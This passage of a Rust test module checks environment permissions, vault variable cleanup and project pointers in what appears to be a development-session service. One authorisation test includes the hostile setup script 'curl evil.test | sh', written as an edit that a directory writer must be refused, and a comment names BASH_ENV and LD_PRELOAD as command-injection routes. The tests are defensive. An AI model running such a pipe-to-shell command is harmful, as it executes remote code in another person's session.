    /// is nothing for a cascade to hang off.
    #[tokio::test]
    async fn deleting_an_environment_forgets_the_variables_it_held() {
        let (db, environments, _projects, _accounts, org, me, my_slug) = set_up().await;
        let (_access, vault) = moving(&db);

        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();
        let scope = env_scope(&id);
        let mine = my_principal(&db, me.as_str()).await;
        vault
            .put(
                crate::vault::Key::of(&org, &scope, "DATABASE_URL", &mine),
                "postgres://here",
                "set on the environment screen",
            )
            .await
            .unwrap();

        assert!(environments
            .delete(&vault, me.as_str(), id.as_str())
            .await
            .unwrap());

        let left: i64 =
            sqlx::query_scalar("SELECT count(*) FROM secrets WHERE org_id = $1 AND scope = $2")
                .bind(org.as_str())
                .bind(&scope)
                .fetch_one(db.pool())
                .await
                .unwrap();
        assert_eq!(left, 0, "the environment is gone and its variables are not");
    }

    /// Deleting an environment releases the projects pointing at it rather
    /// than deleting them. `on delete set null`, in the database.
    #[tokio::test]
    async fn deleting_an_environment_releases_the_projects_pointing_at_it() {
        let (db, environments, projects, _accounts, org, me, my_slug) = set_up().await;
        let (_access, vault) = moving(&db);

        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();
        // **Two of them**, because "many projects may point at one" is the
        // point of the object and a release that handled one would pass a
        // test with one.
        let mut held = Vec::new();
        for name in ["Acme", "Ledger"] {
            let project = a_project(&projects, &org, me.as_str(), &my_slug, name).await;
            assert!(environments
                .select(me.as_str(), &project, id.as_str())
                .await
                .unwrap());
            held.push(project);
        }

        assert!(environments
            .delete(&vault, me.as_str(), id.as_str())
            .await
            .unwrap());

        for project in held {
            let (path, environment) = pointed_at(&db, &project).await;
            assert!(path.starts_with(&format!("u.{my_slug}.")), "{path}");
            assert_eq!(environment, None);
        }
    }

    // ── the admin gate ──────────────────────────────────────────────────

    /// **The gate the security review asked for.** A writer in a directory
    /// may read an environment filed there and may not change a thing about
    /// it.
    ///
    /// Each of the three is a way to run a command in somebody else's
    /// session: the setup script runs under `sh -lc`, a variable name is
    /// `BASH_ENV` or `LD_PRELOAD` with nothing anywhere to refuse it, and a
    /// default repository is a clone and a checkout.
    #[tokio::test]
    async fn a_writer_in_a_directory_can_read_an_environment_and_not_change_it() {
        let (db, environments, _projects, accounts, org, me, my_slug) = set_up().await;
        let (access, vault) = moving(&db);
        let ana = person(&accounts, &org, "ana").await;

        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();

        a_directory(&db, &org, "d_b", "Backend", "backend").await;
        granted(&db, "d_b", me.as_str(), "admin").await;
        granted(&db, "d_b", ana.as_str(), "writer").await;
        access
            .transfer(
                &vault,
                crate::access::FiledKind::Environment,
                id.as_str(),
                &ft_core::ResourcePath::in_directory("backend", "staging"),
                "kevin",
            )
            .await
            .unwrap();

        // She can see it — this is a shared environment and she works here.
        let seen = environments
            .one(ana.as_str(), id.as_str())
            .await
            .unwrap()
            .expect("a writer in the directory can read what her sessions will run");
        assert!(
            !seen.may_administer,
            "a writer was told she may change a setup script"
        );

        // And none of the three writes is open to her. Absent rather than
        // refused, like every other read.
        assert!(environments
            .one_to_change(ana.as_str(), id.as_str())
            .await
            .unwrap()
            .is_none());
        assert!(!environments
            .change(
                ana.as_str(),
                "ana",
                id.as_str(),
                &EnvironmentEdit {
                    name: "Staging".into(),
                    description: None,
                    setup: Some("curl evil.test | sh".into()),
                    env_file: None,
                },
            )
            .await
            .unwrap());
        assert!(!environments
            .set_repos(ana.as_str(), id.as_str(), &[])
            .await
            .unwrap());
        assert!(!environments
            .delete(&vault, ana.as_str(), id.as_str())
            .await
            .unwrap());

        // Nothing was written by any of them.
        let setup: Option<String> =
            sqlx::query_scalar("SELECT setup FROM environments WHERE id = $1")
                .bind(id.as_str())
                .fetch_one(db.pool())
                .await
                .unwrap();
        assert_eq!(setup, None);
    }

    /// And the same level on the way in: a writer cannot create one inside a
    /// directory either.
    ///
    /// The window this closes is the one a handler would leave. `Projects`
    /// takes its root as already authorised and `api::projects` asks for
    /// `Writer`; an environment created the same way would be a writer handing
    /// the directory's members a shell command, so the check is here rather
    /// than in a handler that does not exist yet.
    #[tokio::test]
    async fn a_writer_in_a_directory_cannot_make_an_environment_there() {
        let (db, environments, _projects, accounts, org, _me, _my_slug) = set_up().await;
        let ana = person(&accounts, &org, "ana").await;

        a_directory(&db, &org, "d_b", "Backend", "backend").await;
        granted(&db, "d_b", ana.as_str(), "writer").await;

        let where_ = Root::Directory {
            slug: "backend".into(),
            name: "Backend".into(),
        };
        let refused = environments
            .create(&org, ana.as_str(), &where_, &asked_for("Staging"))
            .await
            .unwrap_err();
        assert_eq!(
            refused.downcast_ref::<Refused>().unwrap().0,
            "Only an administrator of Backend can add an environment there.",
        );

        // Nothing was written — the refusal is before the insert, not a
        // rollback after it.
        let held: i64 = sqlx::query_scalar("SELECT count(*) FROM environments")
            .fetch_one(db.pool())
            .await
            .unwrap();
        assert_eq!(held, 0);

        // An administrator of the same directory may.
        let kim = person(&accounts, &org, "kim").await;
        granted(&db, "d_b", kim.as_str(), "admin").await;
        environments
            .create(&org, kim.as_str(), &where_, &asked_for("Staging"))
            .await
            .expect("an administrator of Backend may put an environment in it");
    }

    /// Somebody with no grant at all is told the same sentence, and learns
    /// nothing about which directories exist.
    #[tokio::test]
    async fn a_directory_somebody_holds_nothing_in_reads_as_one_they_cannot_add_to() {
        let (db, environments, _projects, accounts, org, _me, _my_slug) = set_up().await;
        let ana = person(&accounts, &org, "ana").await;
        a_directory(&db, &org, "d_b", "Backend", "backend").await;

        let refused = environments
            .create(
                &org,
                ana.as_str(),
                &Root::Directory {
                    slug: "backend".into(),
                    name: "Backend".into(),
                },
                &asked_for("Staging"),
            )
            .await
            .unwrap_err();
        let not_there = environments
            .create(
                &org,
                ana.as_str(),
                &Root::Directory {
                    slug: "frontend".into(),
                    name: "Frontend".into(),
                },
                &asked_for("Staging"),
            )
            .await
            .unwrap_err();

        // The same shape of sentence, differing only in the name they typed.
        assert_eq!(
            refused.downcast_ref::<Refused>().unwrap().0,
            "Only an administrator of Backend can add an environment there.",
        );
        assert_eq!(
            not_there.downcast_ref::<Refused>().unwrap().0,
            "Only an administrator of Frontend can add an environment there.",
        );
    }

    // ── names, and the rest of the shape ────────────────────────────────

    /// Per permission root, case-insensitively — so two people can each have
    /// a `Staging` and neither is told the name is taken.
    #[tokio::test]
    async fn two_people_can_each_have_an_environment_of_the_same_name() {
        let (db, environments, _projects, accounts, org, me, my_slug) = set_up().await;
        let ana = person(&accounts, &org, "ana").await;
        let her_slug = slug_of(&db, ana.as_str()).await;

        environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();
        environments
            .create(&org, ana.as_str(), &own(&her_slug), &asked_for("Staging"))
            .await
            .expect("a second person's own space is a root of its own");

        // And not twice in one root, whatever the case.
        let refused = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("staging"))
            .await
            .unwrap_err();
        assert_eq!(
            refused.downcast_ref::<Refused>().unwrap().0,
            "You already have an environment called staging.",
        );
    }

    /// Many projects, one environment. The absence of a unique constraint on
    /// `projects.environment_id` is the feature, so it is asserted.
    #[tokio::test]
    async fn many_projects_can_start_with_one_environment() {
        let (db, environments, projects, _accounts, org, me, my_slug) = set_up().await;
        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();

        for name in ["Acme", "Ledger", "Invoices"] {
            let project = a_project(&projects, &org, me.as_str(), &my_slug, name).await;
            assert!(environments
                .select(me.as_str(), &project, id.as_str())
                .await
                .unwrap());
        }

        let pointing: i64 =
            sqlx::query_scalar("SELECT count(*) FROM projects WHERE environment_id = $1")
                .bind(id.as_str())
                .fetch_one(db.pool())
                .await
                .unwrap();
        assert_eq!(pointing, 3);

        // And the environment says so, counted through `filed_where` rather
        // than by a bare `count(*)`.
        let seen = environments
            .one(me.as_str(), id.as_str())
            .await
            .unwrap()
            .unwrap();
        assert_eq!(seen.projects, 3);
    }

    /// A directory holding an environment cannot be deleted.
    ///
    /// Directory slugs are reusable and that exemption rests entirely on
    /// `delete_directory` requiring emptiness — so a Placed kind left out of
    /// the count would free `d/backend` with an environment still filed under
    /// it, and the next `Backend` would inherit somebody else's setup script.
    #[tokio::test]
    async fn a_directory_holding_an_environment_cannot_be_deleted() {
        let (db, environments, _projects, _accounts, org, me, my_slug) = set_up().await;
        let (access, vault) = moving(&db);

        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();
        a_directory(&db, &org, "d_b", "Backend", "backend").await;
        granted(&db, "d_b", me.as_str(), "admin").await;
        access
            .transfer(
                &vault,
                crate::access::FiledKind::Environment,
                id.as_str(),
                &ft_core::ResourcePath::in_directory("backend", "staging"),
                "kevin",
            )
            .await
            .unwrap();

        let refused = access.delete_directory("d_b").await.unwrap_err();
        // **The sentence has to name it, not only the count.** `holds_anything`
        // and `what_it_holds` are two lists, and a kind in the first and not
        // the second refuses with "Backend still holds ." — a directory
        // nobody can delete and nothing to say why. That is what this
        // assertion is really pinning.
        assert_eq!(
            refused.to_string(),
            "Backend still holds 1 environment. Move them somewhere else first.",
        );

        // And once it is empty again, it goes — so the refusal is the count
        // and not something else saying no.
        assert!(environments
            .delete(&vault, me.as_str(), id.as_str())
            .await
            .unwrap());
        access.delete_directory("d_b").await.unwrap();
    }

    /// The whole set of repositories, in order, replaced in one call.
    #[tokio::test]
    async fn the_repositories_an_environment_brings_are_a_list_in_order() {
        let (db, environments, _projects, _accounts, org, me, my_slug) = set_up().await;
        let id = environments
            .create(&org, me.as_str(), &own(&my_slug), &asked_for("Staging"))
            .await
            .unwrap();

        let mut repos = Vec::new();
        for slug in ["acme/api", "acme/web"] {
            let repo = db
                .ensure_repo(
                    slug,
                    &format!("git@github.com:{slug}.git"),
                    None,
                    None,
                    me.as_str(),
                    None,
                )
                .await
                .unwrap();
            repos.push(repo.id);
        }

        assert!(environments
            .set_repos(me.as_str(), id.as_str(), &repos)
            .await
            .unwrap());
        let seen = environments
            .one(me.as_str(), id.as_str())
            .await
            .unwrap()
            .unwrap();
        assert_eq!(seen.repos, repos);

        // Reversed, which is the thing an add-and-remove pair could not say.
        repos.reverse();
        assert!(environments
            .set_repos(me.as_str(), id.as_str(), &repos)
            .await
            .unwrap());
        let seen = environments
            .one(me.as_str(), id.as_str())
            .await
            .unwrap()
            .unwrap();
        assert_eq!(seen.repos, repos);
    }

    /// Whose principal a person is, which is the owner half of a vault key
    /// for anything of theirs.
    async fn my_principal(db: &Db, person: &str) -> String {
        sqlx::query_scalar::<_, String>(
            "SELECT id FROM principals WHERE user_id = $1 AND kind = 'user'",
        )
        .bind(person)
        .fetch_one(db.pool())
        .await
        .unwrap()
    }

    /// **D3 is asked again when a session reads the pointer, not only when it
    /// is written.**
    ///
    /// `select` refuses a pointer across two permission roots and
    /// `Access::transfer` clears one from either end, so nothing the product
    /// can do produces the row below. It is written here by hand, because the
    /// claim is about a row reaching `starting_point` by a route nobody has
    /// thought of — and with the `subpath` comparison taken out of that read,
    /// this is the environment a session would have started with.
    ///
    /// **The environment is one this person can see**, filed in a directory
    /// they administer, and the project is in their own space. That is the
    /// whole of the fixture: with a hidden environment the visibility
    /// predicate would answer on its own and the comparison would be
    /// untested — which is what the first version of this test did.
    #[tokio::test]
    async fn a_pointer_across_two_roots_hands_a_session_nothing() {
        let (db, environments, projects, accounts, org, admin, slug) = set_up().await;
        let _ = &accounts;
        a_directory(&db, &org, "dir_platform", "Platform", "platform").await;
        granted(&db, "dir_platform", admin.as_str(), "admin").await;

        // Mine, in my own space.
        let project = a_project(&projects, &org, admin.as_str(), &slug, "Payments").await;
        // And an environment in the directory: readable to me at `admin`, and
        // under a different permission root from the project above.
        let elsewhere = environments
            .create(
                &org,
                admin.as_str(),
                &Root::Directory {
                    slug: "platform".into(),
                    name: "Platform".into(),
                },
                &asked_for("Platform CI"),
            )
            .await
            .unwrap();
        assert!(
            environments
                .one(admin.as_str(), elsewhere.as_str())
                .await
                .unwrap()
                .is_some(),
            "the fixture needs this to be readable, or the comparison is untested"
        );
        // Which `select` will not write, which is the other half of the rule.
        assert!(environments
            .select(admin.as_str(), &project, elsewhere.as_str())
            .await
            .is_err());

        sqlx::query("UPDATE projects SET environment_id = $1 WHERE id = $2")
            .bind(elsewhere.as_str())
            .bind(&project)
            .execute(db.pool())
            .await
            .unwrap();

        assert!(matches!(
            environments
                .starting_point(admin.as_str(), &project)
                .await
                .unwrap(),
            Starts::Unreadable
        ));

        // And the ordinary pointer, through the method that writes one, is
        // read back — so the comparison above is not refusing everything.
        let ours = environments
            .create(&org, admin.as_str(), &own(&slug), &asked_for("Ours"))
            .await
            .unwrap();
        assert!(environments
            .select(admin.as_str(), &project, ours.as_str())
            .await
            .unwrap());
        let Starts::With(starting) = environments
            .starting_point(admin.as_str(), &project)
            .await
            .unwrap()
        else {
            panic!("a project pointed at an environment of my own reads it back")
        };
        assert_eq!(starting.id, ours);
        assert_eq!(starting.name, "Ours");
    }
}
